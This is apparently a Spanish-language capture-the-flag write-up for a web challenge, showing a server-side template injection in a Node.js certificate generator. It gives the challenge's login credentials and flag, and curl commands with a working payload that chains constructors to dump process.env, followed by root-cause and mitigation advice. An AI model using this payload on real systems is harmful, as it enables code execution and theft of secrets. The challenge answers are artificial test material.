# EduLab — Certificado a la medida

- **Categoría:** Web — 100 pts
- **Autor:** emanuelle
- **Instancia:** http://chals.tropicalhunters.com:9015
- **Flag:** `TH{ssti_plantilla_de_certificado_rce}`

## Enunciado (verbatim)

> El generador de certificados del campus EduLab deja personalizar la plantilla con marcadores como {{ nombre }}, {{ curso }} y {{ fecha }}. La plantilla se evalúa en el servidor.
>
> Esta es la última estación del laboratorio: para cuando llegues aquí ya habrás recorrido el resto del campus. Rompe el motor de plantillas, ejecuta código en el servidor y lee el secreto que guarda el proceso.

## Vulnerabilidad

**Server-Side Template Injection (SSTI)** en la previsualización de certificados.

La interfaz envía el contenido de la plantilla a `POST /api/certificates/preview`:

```json
{"template":"Certificado para {{ nombre }} — {{ curso }} ({{ fecha }})"}
```

El servidor evalúa expresiones entre `{{ ... }}` sin restringir el contexto ni aislar el motor de plantillas. El comportamiento del motor permite acceder al constructor de `Function` de JavaScript y, desde allí, al objeto global `process` del proceso Node.js.

## Explotación

### 1. Iniciar sesión

```sh
curl -c jar -X POST http://chals.tropicalhunters.com:9015/api/auth/login \
  -H 'content-type: application/json' \
  -d '{"username":"ana","password":"VPJPW5HAYuAUP8uf"}'
```

La respuesta crea la cookie `edulab_token`, necesaria para la API de certificados.

### 2. Confirmar la SSTI

```sh
curl -b jar -X POST http://chals.tropicalhunters.com:9015/api/certificates/preview \
  -H 'content-type: application/json' \
  -d '{"template":"{{7*7}}"}'
```

Respuesta:

```json
{"rendered":"49"}
```

El resultado demuestra que el contenido entre delimitadores no es una sustitución literal: se evalúa como una expresión del lado del servidor.

### 3. Obtener el entorno del proceso

```sh
curl -b jar -X POST http://chals.tropicalhunters.com:9015/api/certificates/preview \
  -H 'content-type: application/json' \
  -d '{"template":"{{ '\''\'\''.constructor.constructor('\''return JSON.stringify(process.env)'\'')() }}"}'
```

El payload encadena:

1. `'' .constructor` para obtener `String`.
2. `.constructor` para obtener `Function`.
3. Un `Function` que devuelve `JSON.stringify(process.env)`.

La respuesta incluye las variables de entorno del proceso, entre ellas:

```json
{"SECRET_FLAG":"TH{ssti_plantilla_de_certificado_rce}"}
```

## Causa raíz

La aplicación trata una plantilla controlada por el usuario como código evaluable. Un motor de plantillas no debe permitir construcciones arbitrarias ni exponer objetos nativos de JavaScript al contexto de renderizado.

## Mitigación

1. No evalúes plantillas que provengan del usuario.
2. Define plantillas en el servidor y acepta solamente datos de entrada con un esquema estricto.
3. Si la personalización es indispensable, utiliza un lenguaje declarativo reducido: un allowlist de marcadores como `nombre`, `curso` y `fecha` que se reemplacen sin evaluación.
4. Nunca incluyas `process`, constructores nativos ni objetos globales en el contexto de plantilla.
5. Ejecuta cualquier renderizador no confiable fuera del proceso principal, con privilegios mínimos y sin secretos de entorno.

> Instancia compartida: se reinicia aproximadamente cada 30 minutos. La vulnerabilidad depende del renderizado de la plantilla y se reproduce después de cada reinicio.
